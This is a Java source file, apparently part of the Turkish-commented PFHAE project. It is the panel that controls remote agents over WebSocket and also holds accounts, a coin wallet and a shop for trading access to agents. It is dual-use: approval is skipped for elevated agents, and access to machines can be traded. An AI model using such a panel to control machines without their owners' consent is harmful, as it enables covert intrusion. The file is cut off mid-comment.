package pfhae;

import java.io.BufferedReader;
import java.io.File;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.WebSocket;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.nio.file.StandardCopyOption;
import java.util.ArrayList;
import java.util.Base64;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.concurrent.CompletionStage;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicReference;
import javax.swing.SwingUtilities;

/**
 * PFHAE Arayüz/Panel (App 1) — tester bilgisayarındaki kontrol paneli.
 *
 * - Test bilgisayarları için agent jar üretir (yanına agent.json ile WS adresi yazar).
 * - Birden çok agent'ı listeler; seçilen agent'a komut gönderir.
 * - Özel WS adresleri girilip hatırlanır (panel\ws_history.txt).
 * - Onay (approval) gelmeden hiçbir komut/dosya işlemi göndermez.
 */
public final class PanelMain {

    private String wsUrl;
    private final String id;
    private final PanelUI ui;
    private final AtomicReference<WebSocket> wsRef = new AtomicReference<>();
    private String token = Token.raw();
    // Faz 4/7 hesap: sunucu = otorite. Oturum token'ı panel'de şifreli saklanır.
    private volatile String acctUser = "";
    private volatile String acctDisplay = "";
    private volatile String acctToken = "";
    private final Path acctFile;
    // Faz 7: şifreli .DB cüzdan/shop deposu (anahtar yalnızca kullanıcı parolasından)
    private final PfDb db = new PfDb(Paths.get(System.getProperty("user.dir", ".")).resolve("panel").resolve("pfe.db"));
    private volatile boolean connected = false;
    private volatile boolean control = false;
    // Bağlantı canlılığı + otomatik yeniden bağlanma.
    private volatile long lastRxMs = 0;
    private volatile long wsOpenedAt = 0;
    private volatile boolean userDisconnect = false;
    private volatile boolean reconnectScheduled = false;
    private final Object reconnectLock = new Object();
    private final Path downloads;
    private final Path wsHistoryFile;
    private final List<String> wsHistory = new ArrayList<>();
    private final List<String> agents = new ArrayList<>();
    private String targetAgent = "";
    private String accessPass = "";
    private final Path passFile;
    private volatile Path pendingDownload;
    private volatile String pendingSessionPass = "";
    private volatile PullState pendingPull;
    private volatile long memBalance = 0;
    private final List<String> memLedger = new java.util.concurrent.CopyOnWriteArrayList<>();

    // Makine kayıt defteri (id -> bilgi; çevrimdışı olanlar da hatırlanır)
    private final Path machinesFile;
    private final Map<String, Machine> machines = new LinkedHashMap<>();

    /** Panelin gördüğü bir makine (çevrimdışı ve çevrimiçi kaydedilir). */
    public static final class Machine {
        public final String id;
        public volatile String host;
        public volatile String ip;
        public volatile boolean online;
        public volatile long lastSeen;
        public volatile String name = "";   // kullanıcı dostu agent adı / alias
        public volatile boolean isPublic = false;
        public volatile String owner = "";
        public Machine(String id, String host, String ip) {
            this.id = id; this.host = host; this.ip = ip;
        }
        public String getDisplayName() {
            if (name != null && !name.trim().isEmpty()) return name.trim() + " (" + id + ")";
            return id;
        }
    }

    public java.util.Collection<Machine> getMachines() {
        return machines.values();
    }

    public Machine getMachine(String id) {
        return id == null ? null : machines.get(id);
    }

    // E2E (şifre doğrulama + uç-uca şifreleme)
    private volatile boolean e2eEnabled = true;
    private volatile boolean e2eActive = false;
    private volatile byte[] e2eKey;
    private String e2ePass, e2ePNonce, e2eANonce;
    private long e2eSeq = 0;
    // Hedef agent yönetici (yükseltilmiş) ise panel onay İSTEMİ gösterilmez.
    private volatile boolean targetAdmin = false;
    private volatile boolean rearming = false;
    // Yükseltme sonrası yeni (yönetici) kopyanın listede geri belirmesini bekliyoruz.
    private volatile boolean elevReplacePending = false;
    private volatile boolean lastListHadTarget = false;
    // "Onay İste" (e_hello) yanıt zaman aşımı: hedef sessiz kalırsa kullanıcıya net mesaj.
    private volatile long helloSentAt = 0;
    private volatile boolean helloWaitRunning = false;
    private final Object helloLock = new Object();
    // Panel kapanıp açılınca kayıtlı şifreyle OTOMATİK yeniden onay (bağlantı başına bir kez).
    private volatile boolean autoReapproveTried = false;

    /** Panel tablosundan arayüzden aç/kapat (E2E zorunlu mod). */
    public void setE2eEnabled(boolean on) { e2eEnabled = on; }
    public boolean isE2eEnabled() { return e2eEnabled; }

    public PanelMain(String url, String id) {
        Map<String, String> pc = readPanelConfig();
        this.wsUrl = (url == null || url.isBlank())
                ? (pc.getOrDefault("ws", "ws://webwss.gelistiriyoruz.com/ws"))
                : url.trim();
        this.id = (id == null || id.isBlank()) ? (pc.getOrDefault("id", "P1")) : id.trim();
        this.ui = new PanelUI(this);
        this.downloads = Paths.get(System.getProperty("user.dir", ".")).resolve("panel").resolve("downloads");
        this.wsHistoryFile = Paths.get(System.getProperty("user.dir", ".")).resolve("panel").resolve("ws_history.txt");
        this.passFile = Paths.get(System.getProperty("user.dir", ".")).resolve("panel").resolve("agent_pass.txt");
        this.machinesFile = Paths.get(System.getProperty("user.dir", ".")).resolve("panel").resolve("machines.txt");
        this.acctFile = Paths.get(System.getProperty("user.dir", ".")).resolve("panel").resolve("account.txt");
        try {
            Files.createDirectories(downloads);
        } catch (Exception ignored) {
        }
        loadWsHistory();
        loadAccessPass();
        loadMachines();
        loadAccount();
        rememberWs(wsUrl);
    }

    // ---------- erişiciler ----------

    /** Jar/exe yanındaki panel.json yapılandırmasını okur ("ws", "id").
     *  Önce yan-dosya (sidecar) denenir; yoksa jar içine gömülü "panel.json"
     *  kaynağı kullanılır (tek dosyalık exe/jar üretimleri). */
    private static Map<String, String> readPanelConfig() {
        Map<String, String> out = new LinkedHashMap<>();
        try {
            String cp = System.getProperty("java.class.path", "");
            if (!cp.isEmpty()) {
                Path first = Paths.get(cp.split(File.pathSeparator)[0]);
                Path cfg = first.toAbsolutePath().getParent().resolve("panel.json");
                if (Files.exists(cfg)) {
                    out.putAll(Msg.parse(Files.readString(cfg, StandardCharsets.UTF_8)));
                    return out;
                }
            }
        } catch (Exception ignored) {
        }
        try (InputStream in = PanelMain.class.getResourceAsStream("/panel.json")) {
            if (in != null) {
                out.putAll(Msg.parse(new String(in.readAllBytes(), StandardCharsets.UTF_8)));
            }
        } catch (Exception ignored) {
        }
        return out;
    }

    public void append(String line) {
        ui.append(line);
    }

    public void setToken(String t) {
        if (t != null && !t.trim().isEmpty()) token = t.trim();
    }

    public boolean hasControl() {
        return control;
    }

    public boolean isConnected() {
        return connected;
    }

    /** Seçili bir hedef makine var mı (butonların etkinlik koşulu). */
    public boolean hasTargetAgent() {
        return targetAgent != null && !targetAgent.trim().isEmpty();
    }

    public String getWsUrl() {
        return wsUrl;
    }

    public String getPanelId() {
        return id;
    }

    public List<String> getWsHistory() {
        return wsHistory;
    }

    public void setWsUrl(String url) {
        if (url != null && !url.isBlank()) {
            wsUrl = url.trim();
            rememberWs(wsUrl);
        }
    }

    public List<String> getAgents() {
        return agents;
    }

    public String getAccessPass() {
        return accessPass;
    }

    public void setAccessPass(String pass) {
        accessPass = pass == null ? "" : pass;
        saveAccessPass();
    }

    private void loadAccessPass() {
        accessPass = CryptoUtil.readSecret(passFile);
    }

    private void saveAccessPass() {
        CryptoUtil.writeSecret(passFile, accessPass);
    }

    // ---------- makine kayıt defteri (id|host|ip|unix-epoch|name|isPublic|owner) ----------

    private void loadMachines() {
        try {
            if (db.isOpen()) {
                loadMachinesFromDb();
            }
            if (Files.exists(machinesFile)) {
                for (String line : Files.readAllLines(machinesFile, StandardCharsets.UTF_8)) {
                    if (line.isBlank()) continue;
                    String[] p = line.split("\\|", -1);
                    if (p.length < 3) continue;
                    Machine mc = new Machine(p[0], p[1], p[2]);
                    if (p.length >= 4) mc.lastSeen = Long.parseLong(p[3]);
                    if (p.length >= 5) mc.name = p[4];
                    if (p.length >= 6) mc.isPublic = "1".equals(p[5]);
                    if (p.length >= 7) mc.owner = p[6];
                    mc.online = false;
                    machines.putIfAbsent(mc.id, mc);
                }
            }
        } catch (Exception ignored) {
        }
    }

    public void loadMachinesFromDb() {
        if (!db.isOpen()) return;
        Map<String, String> snap = db.snapshot();
        for (String k : snap.keySet()) {
            if (k.startsWith("agent.") && k.endsWith(".host")) {
                String id = k.substring(6, k.length() - 5);
                String host = snap.getOrDefault("agent." + id + ".host", "?");
                String ip = snap.getOrDefault("agent." + id + ".ip", "?");
                String name = snap.getOrDefault("agent." + id + ".name", "");
                boolean isPub = "1".equals(snap.getOrDefault("agent." + id + ".isPublic", "0"));
                String owner = snap.getOrDefault("agent." + id + ".owner", "");
                long ls = 0;
                try { ls = Long.parseLong(snap.getOrDefault("agent." + id + ".lastSeen", "0")); } catch (Exception ignored) {}
                Machine mc = machines.get(id);
                if (mc == null) {
                    mc = new Machine(id, host, ip);
                    machines.put(id, mc);
                }
                mc.host = host;
                mc.ip = ip;
                if (!name.isEmpty()) mc.name = name;
                mc.isPublic = isPub;
                mc.owner = owner;
                mc.lastSeen = ls;
            }
        }
    }

    private void saveMachines() {
        try {
            if (db.isOpen()) {
                for (Machine mc : machines.values()) {
                    db.put("agent." + mc.id + ".host", mc.host);
                    db.put("agent." + mc.id + ".ip", mc.ip);
                    db.put("agent." + mc.id + ".name", mc.name);
                    db.put("agent." + mc.id + ".isPublic", mc.isPublic ? "1" : "0");
                    db.put("agent." + mc.id + ".owner", mc.owner);
                    db.put("agent." + mc.id + ".lastSeen", Long.toString(mc.lastSeen));
                }
                db.persist();
            }
            StringBuilder sb = new StringBuilder();
            for (Machine mc : machines.values()) {
                sb.append(mc.id).append('|').append(mc.host).append('|').append(mc.ip)
                        .append('|').append(mc.lastSeen).append('|').append(mc.name)
                        .append('|').append(mc.isPublic ? "1" : "0").append('|').append(mc.owner).append('\n');
            }
            Files.writeString(machinesFile, sb.toString(), StandardCharsets.UTF_8);
        } catch (Exception ignored) {
        }
    }

    // ---------- hesap (Faz 4/7): oturum token'ı şifreli saklanır ----------

    private void loadAccount() {
        try {
            if (!Files.exists(acctFile)) return;
            String raw = CryptoUtil.decode(Files.readString(acctFile, StandardCharsets.UTF_8));
            String[] p = raw.split("\\|", -1);
            if (p.length >= 2) {
                acctUser = p[0];
                acctToken = p[1];
                if (p.length >= 3) acctDisplay = p[2];
                if (p.length >= 4) {
                    try { memBalance = Long.parseLong(p[3]); } catch (Exception ignored) {}
                }
            }
        } catch (Exception ignored) {
        }
    }

    private void saveAccount() {
        try {
            StringBuilder sb = new StringBuilder();
            if (!acctUser.isEmpty()) {
                sb.append(acctUser).append('|').append(acctToken).append('|').append(acctDisplay).append('|').append(memBalance);
            }
            if (acctFile.getParent() != null) Files.createDirectories(acctFile.getParent());
            Files.writeString(acctFile, CryptoUtil.encode(sb.toString()), StandardCharsets.UTF_8);
        } catch (Exception ignored) {
        }
    }

    public String getAcctUser() { return acctUser; }
    public String getAcctDisplay() { return acctDisplay.isEmpty() ? acctUser : acctDisplay; }
    public boolean isLoggedIn() { return !acctToken.isEmpty(); }

    /** Sunucu hesabıyla oturumu ayarlar (giriş/register sonrası). */
    public void setAccount(String user, String display, String token2) {
        acctUser = user == null ? "" : user;
        acctDisplay = display == null ? "" : display;
        acctToken = token2 == null ? "" : token2;
        saveAccount();
    }

    public void logout() {
        acctUser = "";
        acctDisplay = "";
        acctToken = "";
        saveAccount();
        if (ui != null) ui.lockPanelForLogin();
    }

    // ---------- Faz 7: şifreli .DB cüzdan + shop (lisans/slot ölçümü) ----------

    public PfDb getDb() { return db; }

    /** Şifreli .DB'yi kullanıcı parolasıyla açar (anahtar yalnızca paroladan türetilir). */
    public boolean openDb(String pass) {
        return db.open(pass);
    }

    public boolean closeDb() {
        db.close();
        return true;
    }

    public boolean dbOpen() { return db.isOpen(); }

    /** Cüzdan bakiyesi (PfE iç operasyonel kredi). */
    public long walletBalance() {
        if (db.isOpen()) {
            return db.getLong("wallet.balance", memBalance);
        }
        return memBalance;
    }

    /** Kredi ekle/çıkar; kayıt defterine işler. Negatif bakiyeye izin vermez. */
    public boolean walletChange(long amount, String reason) {
        long balance = walletBalance();
        if (balance + amount < 0) return false;
        memBalance = balance + amount;
        memLedger.add(System.currentTimeMillis() + "|+" + amount + "|" + reason);
        if (db.isOpen()) {
            db.putLong("wallet.balance", memBalance);
            long seq = db.getLong("ledger.seq", 0) + 1;
            db.putLong("ledger.seq", seq);
            db.put("ledger." + seq, System.currentTimeMillis() + "|+" + amount + "|" + reason);
            db.persist();
        }
        ui.onBalanceUpdated(memBalance);
        return true;
    }

    public String ledger() {
        if (db.isOpen()) {
            StringBuilder sb = new StringBuilder();
            long n = db.getLong("ledger.seq", 0);
            for (long i = 1; i <= n; i++) {
                String v = db.get("ledger." + i, "");
                if (!v.isEmpty()) sb.append(i).append(": ").append(v).append('\n');
            }
            if (sb.length() > 0) return sb.toString();
        }
        StringBuilder sb = new StringBuilder();
        int i = 1;
        for (String entry : memLedger) {
            sb.append(i++).append(": ").append(entry).append('\n');
        }
        return sb.toString();
    }

    /** Shop ürünü (lisans/slot paketi) — normalde yapılandırma ile doldurulur. */
    public void shopAdd(String sku, String title, long coins) {
        if (!db.isOpen()) return;
        long n = db.getLong("shop.seq", 0) + 1;
        db.putLong("shop.seq", n);
        db.put("shop." + n, sku + "|" + title + "|" + coins);
        db.persist();
    }

    public String shopList() {
        if (!db.isOpen()) return "";
        StringBuilder sb = new StringBuilder();
        long n = db.getLong("shop.seq", 0);
        for (long i = 1; i <= n; i++) {
            String v = db.get("shop." + i, "");
            if (!v.isEmpty()) sb.append(i).append(": ").append(v).append('\n');
        }
        return sb.toString();
    }

    /** Shop'tan bir ürün "satın al" (bakiyeden düşer; metered lisans slotu). */
    public boolean shopBuy(long index) {
        if (!db.isOpen()) return false;
        String item = db.get("shop." + index, "");
        if (item.isEmpty()) return false;
        String[] p = item.split("\\|", -1);
        if (p.length < 3) return false;
        long price = Long.parseLong(p[2].trim());
        String sku = p[0], title = p[1];
        if (!walletChange(-price, "satın al: " + sku + " " + title)) return false;
        long own = db.getLong("owned.seq", 0) + 1;
        db.putLong("owned.seq", own);
        db.put("owned." + own, sku + "|" + title + "|" + System.currentTimeMillis());
        db.persist();
        return true;
    }

    public String ownedList() {
        if (!db.isOpen()) return "";
        StringBuilder sb = new StringBuilder();
        long n = db.getLong("owned.seq", 0);
        for (long i = 1; i <= n; i++) {
            String v = db.get("owned." + i, "");
            if (!v.isEmpty()) sb.append(i).append(": ").append(v).append('\n');
        }
        return sb.toString();
    }

    /** Hesap oturumu değişince yeniden bağlan (yeni acct token ile). */
    public void reconnectNow() {
        userDisconnect = false;
        if (wsRef.get() != null) {
            try { wsRef.get().sendClose(1000, "account"); } catch (Exception ignored) { }
        }
        wsRef.set(null);
        connected = false;
        ui.setConnectionState(false);
        scheduleReconnect();
    }

    /** Agent'a kullanıcı dostu ad/alias ver (veritabanında kalıcı saklanır ve sunucuya iletilir). */
    public void setAgentName(String agentId, String name) {
        if (agentId == null || agentId.isEmpty()) return;
        Machine mc = machines.get(agentId);
        if (mc == null) {
            mc = new Machine(agentId, "", "");
            machines.put(agentId, mc);
        }
        mc.name = name == null ? "" : name.trim();
        if (db.isOpen()) {
            db.put("agent." + agentId + ".name", mc.name);
            db.persist();
        }
        saveMachines();
        if (connected && wsRef.get() != null) {
            try {
                wsRef.get().sendText(Msg.object("type", "agent_set_name", "from", "panel", "to", "server",
                        "agent", agentId, "name", mc.name), true);
            } catch (Exception ignored) {}
        }
        ui.refreshMachineList();
        ui.append("Agent yeniden adlandırıldı: [" + agentId + "] -> " + mc.name);
    }

    /** Agent'ı herkese açık (public) veya özel (private) yap. Sunucu bağlantısı zorunludur. */
    public void toggleAgentPublic(String agentId, boolean isPublic) {
        if (agentId == null || agentId.isEmpty()) return;
        if (!connected || wsRef.get() == null) {
            ui.append("HATA: Sunucuya bağlı değilsiniz! Agent görünürlüğünü değiştirmek için aktif sunucu bağlantısı gereklidir.");
            return;
        }
        try {
            wsRef.get().sendText(Msg.object("type", "agent_set_public", "from", "panel", "to", "server",
                    "agent", agentId, "is_public", isPublic ? "1" : "0"), true);
            ui.append("Sunucuya görünürlük güncelleme isteği gönderildi: [" + agentId + "] -> " + (isPublic ? "Herkese Açık (Public)" : "Özel (Hesaba Bağlı)"));
        } catch (Exception e) {
            ui.append("Görünürlük isteği gönderilemedi: " + e.getMessage());
        }
    }

    /** Sistemdeki gerçek herkese açık (public) ve paylaşılabilir makinelerin listesini döner (.DB Shop pazarı). */
    public List<Machine> getPublicAndAvailableMachines() {
        List<Machine> list = new ArrayList<>();
        String myAcct = getAcctUser();
        for (Machine m : machines.values()) {
            // .DB Shop pazarında: SADECE Herkese Açık (isPublic) olanlar veya kendi kayıtlı agent'larımız listelenir.
            // Başkasına ait Özel (Private) agent'lar asla başkalarının shopunda görünmez ve satılamaz.
            if (m.isPublic || m.owner == null || m.owner.isEmpty() || (myAcct != null && !myAcct.isEmpty() && m.owner.equalsIgnoreCase(myAcct))) {
                list.add(m);
            }
        }
        return list;
    }

    /** Çevrimdışı veya istenmeyen bir agent kaydını panelden sil/unut. */
    public void deleteMachine(String agentId) {
        if (agentId == null || agentId.isEmpty()) return;
        machines.remove(agentId);
        if (db.isOpen()) {
            db.remove("agent." + agentId + ".name");
            db.remove("agent." + agentId + ".host");
            db.remove("agent." + agentId + ".ip");
            db.remove("agent." + agentId + ".isPublic");
            db.remove("agent." + agentId + ".lastSeen");
            db.persist();
        }
        saveMachines();
        ui.refreshMachineList();
        ui.append("Agent kaydı panelden silindi: " + agentId);
    }

    private volatile long lastManualRewardMs = 0;
    private volatile long lastUptimeRewardMs = 0;

    /** PfE Coin Madenciliği / Manuel Etkileşim (Anti-Spam ve 40sn Soğuma Kontrollü). */
    public boolean mineManualPfe(long amount, String reason) {
        long now = System.currentTimeMillis();
        long diff = now - lastManualRewardMs;
        if (diff < 40000) {
            long remainSec = (40000 - diff) / 1000 + 1;
            ui.append("⏳ PfE Madencilik Soğuması: Spam koruması aktif. " + remainSec + " saniye sonra tekrar madencilik yapabilirsiniz.");
            return false;
        }
        lastManualRewardMs = now;
        rewardPfe(Math.min(amount, 5), reason);
        return true;
    }

    /** Her agent bağlantısı, deneyim kazanımı ve shop kullanımı için hesaba ve deftere PfE coin işler. */
    public void rewardPfe(long amount, String reason) {
        walletChange(amount, reason);
        if (connected && wsRef.get() != null && !acctToken.isEmpty()) {
            try {
                wsRef.get().sendText(Msg.object("type", "coin_reward", "from", "panel", "to", "server",
                        "amount", Long.toString(amount), "reason", reason), true);
            } catch (Exception ignored) {
            }
        }
    }

    /** Şifreli .DB aktarım paketi dışa aktar (sunucuda dosya kalmaz). */
    public String exportAgentConfig(String transferPass, String agentId) {
        if (!db.isOpen()) return null;
        rewardPfe(20, "DB Shop paketi dışa aktarımı");
        return db.exportBundle(transferPass, "agent." + agentId);
    }

    /** Şifreli .DB aktarım paketini içe aktar. */
    public boolean importAgentConfig(String transferPass, String bundle) {
        if (!db.isOpen() || bundle == null) return false;
        boolean ok = db.importBundle(transferPass, bundle);
        if (ok) {
            loadMachinesFromDb();
            rewardPfe(20, "DB Shop paketi içe aktarımı");
            ui.refreshMachineList();
        }
        return ok;
    }

    /** Sunucu üzerinden dijital lisans üretir (P2P / Shop paylaşımı). */
    public void createDigitalLicense(String agentId, String type) {
        if (!connected || wsRef.get() == null) {
            ui.append("HATA: Lisans üretmek için sunucuya bağlı olmalısınız.");
            return;
        }
        wsRef.get().sendText(Msg.object("type", "create_license", "from", "panel", "to", "server",
                "agent", agentId, "lic_type", type), true);
    }

    /** Lisans kodunu doğrular ve agent'ı hesaba bağlar (+20 PfE coin ödülü). */
    public void claimDigitalLicense(String code) {
        if (!connected || wsRef.get() == null) {
            ui.append("HATA: Lisansı etkinleştirmek için sunucuya bağlı olmalısınız.");
            return;
        }
        wsRef.get().sendText(Msg.object("type", "claim_license", "from", "panel", "to", "server",
                "code", code), true);
    }

    /** Agent devri / herkese açma (agent kapalıysa sunucu kuyruğuna alınır). */
    public void sendAgentHandover(String agentId, String newOwner, boolean isPublic) {
        if (!connected || wsRef.get() == null) {
            ui.append("HATA: Devir/Lisans aktarımı için sunucuya bağlı olmalısınız.");
            return;
        }
        wsRef.get().sendText(Msg.object("type", "agent_handover", "from", "panel", "to", "server",
                "agent", agentId, "new_owner", newOwner, "is_public", isPublic ? "1" : "0"), true);
        ui.append("Sunucuya devir/lisans isteği gönderildi: [" + agentId + "] -> " + (isPublic ? "everyone" : newOwner));
    }

    public void bindCurrentAgent() {
        if (acctToken.isEmpty() || !hasTargetAgent()) { ui.append("Hesap gerekli veya hedef yok."); return; }
        sendAgent(Msg.object("type", "account_bind", "ver", 1,
                "from", "panel", "to", toAgent(), "acct", acctToken));
        ui.append("Agent hesaba bağlanıyor: " + targetAgent);
        rewardPfe(20, "Agent hesaba bağlama");
    }

    public void setTargetAgent(String id) {
        targetAgent = id == null ? "" : id.trim();
        if (!targetAgent.isEmpty()) {
            ui.append("Hedef agent: " + targetAgent);
        }
    }

    /** Sunucudan güncel agent listesini yeniden ister. */
    public void refreshAgents() {
        if (!connected) {
            ui.append("Önce sunucuya bağlan.");
            return;
        }
        wsRef.get().sendText(Msg.object("type", "list_agents", "ver", 1,
                "from", "panel", "to", "server"), true);
    }

    /** Faz 3 — sunucu istatistiğini yeniden ister. */
    public void requestServerInfo() {
        if (!connected) {
            append("Önce sunucuya bağlan.");
            return;
        }
        try {
            wsRef.get().sendText(Msg.object("type", "server_info", "ver", 1,
                    "from", "panel", "to", "server"), true);
        } catch (Exception ignored) {
        }
    }

    /** Faz 3 — yeni bir Node WS sunucusunu (bu makinede) başlatmayı dener. */
    public void startNewServer(String name, int port, boolean tls) {
        new Thread(() -> {
            try {
                Path root = Paths.get(System.getProperty("user.dir", ".")).resolve("server");
                Path script = root.resolve("server.mjs");
                File dir = root.toFile();
                java.util.List<String> cmd = new java.util.ArrayList<>();
                cmd.add("node");
                cmd.add(script.getFileName().toString());
                cmd.add(String.valueOf(port));
                cmd.add(name == null || name.isBlank() ? "PFHAE" : name.trim());
                ProcessBuilder pb = new ProcessBuilder(cmd);
                pb.directory(dir);
                if (!tls) pb.environment().put("PFHAE_TLS", "0");
                pb.redirectErrorStream(true).redirectOutput(new File(root.resolve("server_"+port+".log").toString()));
                Process p = pb.start();
                append("Yeni sunucu başlatıldı (deneme): node " + script.getFileName()
                        + " " + port + " " + name + (tls ? " [wss]" : " [ws]"));
                p.getOutputStream().close();
                // Birkaç saniye sonra okunabilirlik kontrolü: process çıkarsa hata ekrana
                Thread.sleep(1500);
                if (!p.isAlive()) {
                    int code = p.exitValue();
                    append("Sunucu kurulamadı (exit " + code + ") — node yüklü mü? "
                            + "Log: server\\server_" + port + ".log");
                }
            } catch (Exception ex) {
                append("Yeni sunucu başlatılamadı: " + ex.getMessage());
            }
        }).start();
    }

    /** Gönderimlerde kullanılacak hedef (seçili yoksa varsayılan "agent"). */
    public String toAgent() {
        return targetAgent.isEmpty() ? "agent" : targetAgent;
    }

    public List<String> getAgentIds() {
        synchronized (agents) {
            return new ArrayList<>(agents);
        }
    }

    // ---------- WS geçmişi ----------

    private void rememberWs(String url) {
        if (url == null || url.isBlank()) return;
        if (!wsHistory.contains(url)) {
            wsHistory.add(0, url);
            if (wsHistory.size() > 8) wsHistory.remove(wsHistory.size() - 1);
        }
        saveWsHistory();
    }

    private void loadWsHistory() {
        try {
            if (Files.exists(wsHistoryFile)) {
                String raw = CryptoUtil.decode(Files.readString(wsHistoryFile, StandardCharsets.UTF_8));
                for (String line : raw.split("\r?\n")) {
                    if (!line.isBlank()) wsHistory.add(line.trim());
                }
            }
        } catch (Exception ignored) {
        }
    }

    private void saveWsHistory() {
        try {
            Files.writeString(wsHistoryFile, CryptoUtil.encode(String.join("\n", wsHistory)),
                    StandardCharsets.UTF_8);
        } catch (Exception ignored) {
        }
    }

    // ---------- bağlantı ----------

    public void connect() {
        userDisconnect = false;
        String eff = wsUrl;
        if (wsUrl.startsWith("http://")) eff = "ws://" + wsUrl.substring(7);
        else if (wsUrl.startsWith("https://")) eff = "wss://" + wsUrl.substring(8);
        ui.append("Sunucuya bağlanılıyor: " + eff);
        try {
            HttpClient.Builder hb = HttpClient.newBuilder();
            if (WssTrust.isLocalWss(eff)) {
                hb.sslContext(WssTrust.context());
                ui.append("wss şifreli (pinned sertifika) kullanılıyor.");
            }
            HttpClient client = hb.build();
            Listener listener = new Listener();
            WebSocket ws = client.newWebSocketBuilder()
                    .buildAsync(URI.create(eff), listener)
                    .join();
            wsRef.set(ws);
            wsOpenedAt = System.currentTimeMillis();
            lastRxMs = System.currentTimeMillis();
        } catch (Throwable e) {
            ui.append("Bağlantı kurulamadı: " + e.getMessage());
            ui.setConnectionState(false);
            scheduleReconnect();
        }
    }

    // ---------- hesap (Faz 4/7) HTTP ile sunucu otoritesine ----------

    private String httpBase() {
        String u = wsUrl == null ? "" : wsUrl.trim();
        if (u.startsWith("wss://")) u = "https://" + u.substring(6);
        else if (u.startsWith("ws://")) u = "http://" + u.substring(5);
        int slash = u.indexOf('/', 8);
        if (slash > 0) u = u.substring(0, slash);
        return u;
    }

    /** Sonuç: "OK" veya "ERR:mesaj". */
    public String accountHttp(String path, String jsonBody) {
        try {
            HttpClient hc = HttpClient.newBuilder().connectTimeout(java.time.Duration.ofSeconds(8)).build();
            java.net.http.HttpRequest req = java.net.http.HttpRequest.newBuilder()
                    .uri(URI.create(httpBase() + path))
                    .header("Content-Type", "application/json")
                    .timeout(java.time.Duration.ofSeconds(10))
                    .POST(java.net.http.HttpRequest.BodyPublishers.ofString(jsonBody))
                    .build();
            java.net.http.HttpResponse<String> resp = hc.send(req,
                    java.net.http.HttpResponse.BodyHandlers.ofString());
            Map<String, String> j = Msg.parse(resp.body());
            if (resp.statusCode() == 200 && "1".equals(Msg.get(j, "ok", "0"))) {
                String tok = Msg.get(j, "token", "");
                String credits = Msg.get(j, "credits", "0");
                return "OK:" + tok + ":" + credits;
            }
            return "ERR:" + Msg.get(j, "error", "bilinmeyen hata (" + resp.statusCode() + ")");
        } catch (Exception e) {
            return "ERR:" + e.getMessage();
        }
    }

    public String accountLogin(String user, String pass) {
        String r = accountHttp("/api/login", Msg.object("username", user, "password", pass));
        if (r.startsWith("OK:")) {
            String[] parts = r.substring(3).split(":", 2);
            String tok = parts[0];
            if (parts.length > 1) {
                try { memBalance = Long.parseLong(parts[1]); } catch (Exception ignored) {}
            }
            setAccount(user, user, tok);
            saveAccount();
            if (ui != null) ui.onBalanceUpdated(memBalance);
            return "OK";
        }
        return r;
    }

    public String accountRegister(String user, String pass, String display) {
        String r = accountHttp("/api/register", Msg.object("username", user, "password", pass, "display", display));
        if (r.startsWith("OK:")) return "OK";
        return r;
    }

    /** Sunucudan gerçek hesaplanan PfE piyasa istatistiklerini (fiyat, hacim, arz vb.) ister. */
    public void requestMarketStats() {
        if (connected && wsRef.get() != null) {
            try {
                wsRef.get().sendText(Msg.object("type", "get_market", "from", "panel", "to", "server"), true);
                return;
            } catch (Exception ignored) {}
        }
        new Thread(() -> {
            try {
                HttpClient hc = HttpClient.newBuilder().connectTimeout(java.time.Duration.ofSeconds(4)).build();
                java.net.http.HttpRequest req = java.net.http.HttpRequest.newBuilder()
                        .uri(URI.create(httpBase() + "/api/market"))
                        .timeout(java.time.Duration.ofSeconds(6))
                        .GET()
                        .build();
                java.net.http.HttpResponse<String> resp = hc.send(req, java.net.http.HttpResponse.BodyHandlers.ofString());
                if (resp.statusCode() == 200) {
                    Map<String, String> m = Msg.parse(resp.body());
                    ui.updateMarketStats(m);
                }
            } catch (Exception ignored) {}
        }, "pfhae-market-poll").start();
    }

    /** Bağlantı koparsa geri çekmeli (backoff) otomatik yeniden dener — tek döngü. */
    private void scheduleReconnect() {
        if (userDisconnect) return;
        synchronized (reconnectLock) {
            if (reconnectScheduled) return;
            reconnectScheduled = true;
        }
        new Thread(() -> {
            int delay = 3000;
            try {
                while (!userDisconnect && wsRef.get() == null && !connected) {
                    try {
                        Thread.sleep(delay);
                    } catch (InterruptedException ignored) {
                        break;
                    }
                    if (userDisconnect || wsRef.get() != null || connected) break;
                    ui.append("Yeniden bağlanılıyor (" + (delay / 1000) + " sn sonra)...");
                    connect();
                    delay = Math.min(delay * 2, 60000);
                }
            } finally {
                synchronized (reconnectLock) {
                    reconnectScheduled = false;
                }
            }
        }, "panel-reconnect").start();
    }

    /** Sağlıklı ama sessiz bağlantıları koparmayız. Ölü soket, karşı tarafın
     *  yanıt verememesiyle değil GÖNDERİMİN hata üretmesiyle anlaşılır. Bunun
     *  için 25 sn'de bir hafif "keepalive" göndeririz; soket ölüyse gönderim
     *  onError/onClose tetikler ve yeniden bağlanırız. */
    private void startKeepalive() {
        Thread k = new Thread(() -> {
            while (true) {
                try {
                    Thread.sleep(25000);
                } catch (InterruptedException e) {
                    return;
                }
                if (connected) {
                    try {
                        WebSocket w = wsRef.get();
                        if (w != null) w.sendText(Msg.object("type", "keepalive", "from", "panel"), true);
                    } catch (Exception ignored) {
                    }
                }
            }
        }, "panel-keepalive");
        k.setDaemon(true);
        k.start();
    }

    /** El sıkışma koruması: TCP açıldı ama 20 sn içinde handshake_ok gelmediyse
     *  bağlantı takılmış demektir — kapatıp yeniden deniyoruz. */
    private void startConnectionGuard() {
        Thread g = new Thread(() -> {
            while (true) {
                try {
                    Thread.sleep(10000);
                } catch (InterruptedException e) {
                    return;
                }
                if (wsRef.get() != null && !connected && wsOpenedAt != 0
                        && System.currentTimeMillis() - wsOpenedAt > 20000) {
                    ui.append("Sunucu el sıkışmayı tamamlamadı — bağlantı yenileniyor...");
                    wsOpenedAt = 0;
                    try {
                        WebSocket w = wsRef.get();
                        if (w != null) w.abort();
                    } catch (Exception ignored) {
                    }
                }
            }
        }, "panel-wsguard");
        g.setDaemon(true);
        g.start();
    }

    /** Otomatik akıllı liste ve durum yenileyici: Sunucuya bağlıyken 3.5 saniyede bir
